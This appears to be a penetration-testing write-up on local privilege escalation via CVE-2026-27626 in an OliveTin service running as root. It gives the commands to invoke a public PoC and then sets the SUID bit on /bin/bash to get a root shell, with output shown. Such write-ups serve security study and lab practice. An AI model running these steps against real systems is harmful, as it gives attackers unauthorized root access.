# OliveTin action execution (CVE-2026-27626)

## Identify the local service

After obtaining a local account, inspect local listeners, the service context, and its action configuration. In the observed path, OliveTin listened on TCP/1337, ran as root, and its configuration included a backup action:

```bash
systemctl status OliveTin
cat /opt/OliveTin/OliveTin-linux-amd64/config.yaml
```

Relevant excerpts from the configuration:

```yaml
listenAddressSingleHTTPFrontend: 0.0.0.0:1337
authLocalUsers:
  enabled: true
...
  - title: Run backup script
    shell: /opt/backupScript.sh
    shellAfterCompleted: "apprise -t 'Notification: Backup script completed' -b 'The backup script completed with code {{ exitCode}}. The log is: \n {{ output }} '"
```

`pspy64` also showed `/usr/local/bin/OliveTin` running as UID `0`. A [Socat port forward](../lateral-movement/tunneling-pivoting/socat.md) from TCP/8080 to local TCP/1337 exposed the interface for inspection; it displayed version `3000.10.0`. The notes do not show the PoC's internal request or establish which action field it abused.

## Run the observed PoC

The [CVE-2026-27626 PoC](https://github.com/0xh7ml/CVE-2026-27626-PoC) was transferred to the target and run against the local HTTP service. The first command's output included `uid=0(root)` amid backup-script errors:

```bash
python3 CVE-2026.27626.py -u http://127.0.0.1 -p 1337 -x id
```

```text
[+] Execution ID: d9d4f052-9bbb-428f-886d-0e8d7828bb0e
uid=0(root) gid=0(root) groups=0(root)
sh: 1: cannot create /opt/backups/backup.sql: Directory nonexistent
```

The same PoC then set the SUID bit on Bash. The file mode and effective UID confirmed the result:

```bash
python3 CVE-2026.27626.py -u http://127.0.0.1 -p 1337 -x 'chmod +s /bin/bash'
ls -la /bin/bash
/bin/bash -p
id
```

```text
-rwsr-sr-x 1 root root ... /bin/bash
uid=1000(USER) gid=1000(USER) euid=0(root) egid=0(root)
```
